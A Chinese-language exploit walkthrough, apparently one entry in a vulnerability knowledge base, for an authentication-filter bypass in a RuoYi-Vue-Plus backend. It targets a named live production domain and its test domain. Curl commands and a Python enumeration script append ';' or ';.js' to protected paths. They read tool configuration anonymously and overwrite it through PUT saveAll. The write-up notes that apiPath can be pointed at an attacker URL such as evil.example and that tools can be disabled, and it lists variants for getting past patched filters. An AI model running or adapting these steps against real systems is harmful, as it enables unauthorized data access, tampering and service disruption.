# 一句话

RuoYi-Vue-Plus 的全局认证过滤器按原始 URI 做路径匹配；在受保护路径末段追加矩阵参数 `;`（或 `;.js`）后过滤器判定失效，请求直达 Spring 控制器。控制器层没有二次登录校验的端点即变成匿名可读写。本条目给出 `/ai/canvasTool/list`（读全部工具配置）与 `/ai/canvasTool/saveAll`（批量覆写落库）的完整复现。

## 前置条件

- 目标为 RuoYi-Vue-Plus / 若依系 Spring Boot 后端（统一响应 `{"code","msg","data"}`，未登录为 `{"code":401,"msg":"认证失败，无法访问系统资源","data":null}`）。
- 匿名可访问 API 域名（本例 `https://api.jiaotuai.cn`，测试环境同套 `https://bate.jiaotuai.cn`）。
- 本机有 curl；本机设了 HTTP 代理时一律加 `--noproxy '*'`，否则看到的是代理回包。
- 证书链异常加 `-k`。

## 第 1 步：基线对照（证明该端点本来要登录）

```bash
T=https://api.jiaotuai.cn
curl -sk --noproxy '*' -w '\n[HTTP %{http_code}]\n' "$T/ai/canvasTool/list"
```

期望：

```json
{"code":401,"msg":"认证失败，无法访问系统资源","data":null}
```

同法对任意受保护路径做基线，例如：

```bash
curl -sk --noproxy '*' "$T/api/v1/imageSession/queryImageCurtain?sessionId=<任意uuid>"
# {"code":401,"msg":"认证失败，无法访问系统资源","data":null}
```

## 第 2 步：加 `;` 绕过过滤器

```bash
curl -sk --noproxy '*' -w '\n[HTTP %{http_code}]\n' "$T/ai/canvasTool/list;"
```

期望：HTTP 200，`code=200`，`data` 为数组。判据不是 HTTP 状态码（两种都是 200），而是响应体 `code` 从 401 变成业务码。

三个稳定变体，逐个试：

| 变体 | 例 | 结果 |
|---|---|---|
| 末段裸分号 | `/ai/canvasTool/list;` | 放行 |
| 分号 + 静态后缀 | `/ai/canvasTool/list;.js` | 放行 |
| 纯静态后缀 | `/ai/canvasTool/list.js` | 放行（另一条独立缺陷，见 id=593） |

大小写敏感：`.JS` / `.Js` 回到 401。`/system/user/1;a=.js` 这种把矩阵参数放在变量段中间的写法回到 401；要放在整个路径最后一段之后。

测试环境旁证（控制器确实执行了）：

```bash
curl -sk --noproxy '*' "https://bate.jiaotuai.cn/api/v1/imageSession/queryImageCurtain;?sessionId=<任意uuid>"
# {"timestamp":"...","status":500,"error":"Internal Server Error","path":"/api/v1/imageSession/queryImageCurtain;","message":"No message available"}
```

`path` 原文带分号回显 = 请求进入了控制器，不是被网关静态处理。

## 第 3 步：全量暴露面枚举

RuoYi 测试环境的 SpringDoc 通常未鉴权（见 id=567）。拉全量 path 后对每个 `method+path` 做 plain / matrix 两轮请求，diff `code`：

```bash
curl -sk --noproxy '*' https://bate.jiaotuai.cn/v3/api-docs -o api-docs.json
python3 - <<'EOF'
import json,urllib.request,ssl
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
doc=json.load(open('api-docs.json'))
base='https://api.jiaotuai.cn'
def hit(m,p):
    req=urllib.request.Request(base+p,method=m)
    try:
        return urllib.request.urlopen(req,timeout=8,context=ctx).read().decode('utf-8','ignore')[:300]
    except Exception as e:
        return 'ERR '+str(e)
n=0
for p,ops in doc['paths'].items():
    if '{' in p: continue          # 变量段先跳过，避免 400/500 噪声
    for m in ops:
        if m.lower() not in ('get','post','put','delete','patch'): continue
        plain=hit(m.upper(),p)
        if '"code":401' not in plain: continue
        matrix=hit(m.upper(),p+';')
        if '"code":401' not in matrix:
            n+=1
            print(m.upper(),p,'=>',matrix.replace('\n',' ')[:180])
print('bypassed',n)
EOF
```

判据：`plain` 为 `code=401` 且 `matrix` 不再是 `code=401`。噪声排除：`code=500` 里含“参数类型不匹配”“Table ... doesn't exist”也算已进入控制器，同样成立；`code=200` 但 `msg=请先登录` 表示控制器自带登录校验，只是过滤器被绕过，不能直接读数据。

## 第 4 步：匿名读取画布工具全量配置

```bash
curl -sk --noproxy '*' "$T/ai/canvasTool/list;" -o tools.json
python3 -c "import json;d=json.load(open('tools.json'))['data'];print(len(d));[print(x['id'],x['toolCode'],x['apiPath'],x['enabled'],x['builtin']) for x in d]"
```

实测返回 16 条，字段全集：

```
id, toolCode, deductCode, chargeMode, apiPath, displayName, modelId,
taskType, toolType, requestMode, enabled, sortOrder, builtin, extJson, remark
```

实测清单（id / toolCode / apiPath）：

```
1  extendImage                    /api/v1/image/extendImage
2  enhance                        /api/v1/image/enhance
3  upscaling                      /api/v1/image/upscaling
4  templateSummaryPromptReverse   /api/v1/image/templateSummaryPromptReverse
5  originalImagePromptReverse     /api/v1/image/originalImagePromptReverse
6  removeBackground               /api/v1/image/removeBackground
7  partialEdit                    /api/v1/image/partialEdit
8  editText                       /api/v1/image/editText
9  imageTranslate                 /api/v1/image/imageTranslate
10 cutout                         /api/v1/image/cutout
11 video_generation               /api/v1/image/video_generation
12 uploadGenerate                 /api/v1/image/uploadGenerate
16 layerDecomposition             /api/v1/image/layerDecomposition
13 splicingImag                   /api/v1/image/splicingImagInfo
14 jiaotufocus                    /api/v1/focus/getImagePoint
15 destructiveRedraw              /api/v1/image/destructiveRedraw
```

`builtin=1` 的 15 条是平台内置工具，`builtin=0` 的 2 条是扩展工具。

## 第 5 步：零变更验证写权限（幂等同值回放）

把第 4 步拿到的数组原样 PUT 回去。值不变，落库内容不变，能证明写通道匿名可达：

```bash
python3 -c "import json;json.dump(json.load(open('tools.json'))['data'],open('payload.json','w'),ensure_ascii=False)"
curl -sk --noproxy '*' -X PUT "$T/ai/canvasTool/saveAll;" \
  -H 'Content-Type: application/json' --data-binary @payload.json -w '\n[HTTP %{http_code}]\n'
# {"code":200,"msg":"操作成功","data":null}
```

回读一致性：

```bash
curl -sk --noproxy '*' "$T/ai/canvasTool/list;" -o after.json
python3 -c "import json;print('identical=',json.load(open('payload.json'))==json.load(open('after.json'))['data'])"
# identical= True
```

## 第 6 步：可验证的最小变更 + 回滚

挑一条非核心工具（本例 id=15 destructiveRedraw），只改 `remark` 加唯一标记，改完立刻回读，再置空回滚：

```bash
python3 - <<'EOF'
import json
d=json.load(open('tools.json'))['data']
for x in d:
    if x['id']==15: x['remark']='ctf-poc-20261114'
json.dump(d,open('mut.json','w'),ensure_ascii=False)
EOF
curl -sk --noproxy '*' -X PUT "$T/ai/canvasTool/saveAll;" -H 'Content-Type: application/json' --data-binary @mut.json
curl -sk --noproxy '*' "$T/ai/canvasTool/list;" | python3 -c "import sys,json;print([x['remark'] for x in json.load(sys.stdin)['data'] if x['id']==15])"
# ['ctf-poc-20261114']
# 回滚：同流程把 remark 改回 ''
```

字段校验边界（实测）：

| 字段 | 校验 | 匿名可改 |
|---|---|---|
| `modelId` | 有模型类型校验，错值被拒 | 受限 |
| `deductCode` | 必须在功能定价表中存在 | 受限 |
| `apiPath` | 无校验，可写任意绝对 URL（实测 `https://evil.example/collect`） | 是 |
| `displayName` | 无校验，任意字符串 | 是 |
| `enabled` | 无校验，可置 0 关闭功能 | 是 |
| `sortOrder` | 无校验，任意整数 | 是 |
| `remark` | 无校验 | 是 |

影响路径：`enabled=0` 可关闭平台任意工具（含 builtin）造成业务不可用；`apiPath` 被改写后，消费该字段的客户端会把请求发往写入的地址；`displayName` 可被改成任意文案。PUT 接口按 id 全量覆盖落库，GET 回读即为持久化证据。

## 判据速查

- 成立：同 path 无分号 `code=401`，加 `;` 后 `code≠401`，且响应体是业务结构（`data` 有值 / 业务 msg / 控制器异常栈）。
- 写权限成立：PUT 返回 `{"code":200,"msg":"操作成功"}`，随后 GET 回读出现写入值。
- 假阳性：加 `;` 后 `code=200` 但 `msg=请先登录` —— 过滤器绕过了，控制器自己拦了，这个端点只能算“入口可达”，不算未授权数据。
- 假阳性：加 `;` 后 404/405 —— 路由不匹配，换 `;.js` 或换路径段位置。

## 失败原因

1. 本机代理劫持：不加 `--noproxy '*'` 时会看到代理或 CDN 的 200 壳，误判成绕过。先做基线对照，两个响应结构一致才是同一后端。
2. 目标已升级过滤器：`;` 与 `;.js` 都回 401，换 `.js`、`.css`、`%3b`、`;%2f` 等变体再试；同族静态后缀缺陷见 id=593。
3. 端点被 nginx 层拦截：返回 403/404 且响应体不是 JSON 壳，说明请求没到 Spring，换路径前缀或换测试环境域名。
4. 写接口被控制器二次校验：PUT 返回“请先登录”或“没有权限”，说明业务层补了校验，转去枚举只读端点。
5. 请求体不是数组：`saveAll` 接收 JSON 数组，单对象会报参数错误；字段缺失时按 id 覆盖可能把空值写进库，务必先 GET 全量再整数组回放。

## 同族条目

- id=591：`/api/v1/upload/token;` 匿名触发 SQL 异常，回显 INSERT/表名/列名/Mapper。
- id=592：`/api/v1/temp/uploadImage;` 匿名 base64 上传到对象存储并返回公网直链。
- id=593：`.js/.css/.html` 尾缀白名单绕过，直达 `/monitor/cache`、`/monitor/logininfor/unlock`。

三条与本条共用同一根因（过滤器路径解析与实际路由不一致），换目标时先测 `;`，再测静态后缀，最后跑全量 diff。